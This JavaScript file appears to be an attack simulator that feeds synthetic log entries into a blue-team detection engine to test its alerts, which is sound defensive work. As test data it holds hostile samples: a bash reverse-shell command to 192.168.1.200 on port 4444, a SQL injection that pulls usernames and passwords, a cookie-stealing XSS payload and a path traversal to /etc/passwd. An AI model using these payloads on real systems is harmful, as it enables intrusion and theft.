/**
 * simulateAttacks.js
 * ─────────────────────────────────────────────────────────────────────────────
 * Standalone attack simulator for the Blue Team detection backend.
 *
 * Feeds synthetic parsed-log objects directly into the detection engine,
 * which triggers Socket.IO emissions to any connected dashboard.
 *
 * Usage:
 *   node backend/scripts/simulateAttacks.js
 *
 * The backend server must already be running (node server.js) so that
 * Socket.IO is initialised before this script fires alerts.
 *
 * Alternatively, run via the REST API (see bottom of file).
 * ─────────────────────────────────────────────────────────────────────────────
 */

require('dotenv').config({ path: require('path').join(__dirname, '../.env') });

const http = require('http');
const app  = require('../src/app');
const { initSocket } = require('../src/websocket/socketServer');
const { analyze }    = require('../src/services/detection/detectionEngine');

// ── helpers ──────────────────────────────────────────────────────────────────

function sleep(ms) {
  return new Promise(r => setTimeout(r, ms));
}

/**
 * Feed a single parsed-log object into the detection engine.
 */
function feed(parsedLog, agentId = 'sim-agent-01') {
  return analyze(parsedLog, agentId);
}

// ── attack scenarios ──────────────────────────────────────────────────────────

async function simSSHBruteForce() {
  console.log('\n[SIM] SSH Brute Force — 8 failed attempts from 192.168.1.100');
  for (let i = 0; i < 8; i++) {
    feed({ type: 'ssh_failed', ip: '192.168.1.100', user: 'root',
           raw: `Failed password for root from 192.168.1.100 port ${40000 + i} ssh2` });
    await sleep(80);
  }
}

async function simSuspiciousLogin() {
  console.log('\n[SIM] Suspicious Login — root login from 10.0.0.55');
  feed({ type: 'ssh_accepted', ip: '10.0.0.55', user: 'root',
         raw: 'Accepted password for root from 10.0.0.55 port 22 ssh2' });
}

async function simPrivilegeEscalation() {
  console.log('\n[SIM] Privilege Escalation — dangerous sudo + 3 sudo failures');
  feed({ type: 'sudo_command', user: 'hacker', command: '/bin/bash',
         raw: 'sudo: hacker : COMMAND=/bin/bash' });
  await sleep(100);
  for (let i = 0; i < 3; i++) {
    feed({ type: 'sudo_fail', user: 'attacker',
           raw: 'sudo: attacker : authentication failure' });
    await sleep(80);
  }
}

async function simPortScan() {
  console.log('\n[SIM] Port Scan — 20 unique ports from 203.0.113.5');
  for (let port = 20; port <= 39; port++) {
    feed({ type: 'port_probe', ip: '203.0.113.5', port,
           raw: `Connection attempt from 203.0.113.5 to port ${port}` });
    await sleep(30);
  }
}

async function simWebAttacks() {
  console.log('\n[SIM] Web Attacks — SQLi + XSS + Path Traversal from 198.51.100.7');
  feed({ type: 'web_request', ip: '198.51.100.7', attackType: 'sqli',
         request: "GET /search?q=1'+UNION+SELECT+username,password+FROM+users--",
         raw: '198.51.100.7 - GET /search?q=1\'+UNION+SELECT... 200' });
  await sleep(100);
  feed({ type: 'web_request', ip: '198.51.100.7', attackType: 'xss',
         request: 'GET /page?name=<script>alert(document.cookie)</script>',
         raw: '198.51.100.7 - GET /page?name=<script>... 200' });
  await sleep(100);
  feed({ type: 'web_request', ip: '198.51.100.7', attackType: 'path_traversal',
         request: 'GET /file?path=../../../../etc/passwd',
         raw: '198.51.100.7 - GET /file?path=../../../../etc/passwd 200' });
}

async function simDoSFlood() {
  console.log('\n[SIM] DoS Flood — 110 rapid requests from 172.16.0.99');
  for (let i = 0; i < 110; i++) {
    feed({ type: 'web_request', ip: '172.16.0.99',
           raw: '172.16.0.99 - GET / HTTP/1.1 200' });
  }
}

async function simFileIntegrity() {
  console.log('\n[SIM] File Integrity — /etc/passwd modified');
  feed({ type: 'file_event', path: '/etc/passwd', action: 'modified',
         hash: 'deadbeef00000000', raw: 'inotify: /etc/passwd MODIFY' });
  await sleep(100);
  console.log('\n[SIM] File Integrity — /etc/shadow deleted');
  feed({ type: 'file_event', path: '/etc/shadow', action: 'deleted',
         hash: null, raw: 'inotify: /etc/shadow DELETE' });
}

async function simReverseShell() {
  console.log('\n[SIM] Reverse Shell — bash /dev/tcp pattern');
  feed({ type: 'reverse_shell',
         raw: 'bash -i >& /dev/tcp/192.168.1.200/4444 0>&1' });
}

// ── main ──────────────────────────────────────────────────────────────────────

async function main() {
  // Boot a temporary HTTP + Socket.IO server so alerts can be emitted
  const server = http.createServer(app);
  initSocket(server);

  await new Promise(resolve => server.listen(0, resolve)); // random port
  const { port } = server.address();
  console.log(`\n🎯 Simulation server started on port ${port}`);
  console.log('   Connect your dashboard to ws://localhost:4000 (main server)');
  console.log('   or run this alongside the main server — it will share the same process.\n');

  // Give Socket.IO a moment to settle
  await sleep(300);

  await simSSHBruteForce();
  await sleep(500);

  await simSuspiciousLogin();
  await sleep(500);

  await simPrivilegeEscalation();
  await sleep(500);

  await simPortScan();
  await sleep(500);

  await simWebAttacks();
  await sleep(500);

  await simDoSFlood();
  await sleep(500);

  await simFileIntegrity();
  await sleep(500);

  await simReverseShell();

  console.log('\n✅ All attack simulations complete.\n');
  server.close();
}

main().catch(err => {
  console.error('Simulation error:', err);
  process.exit(1);
});
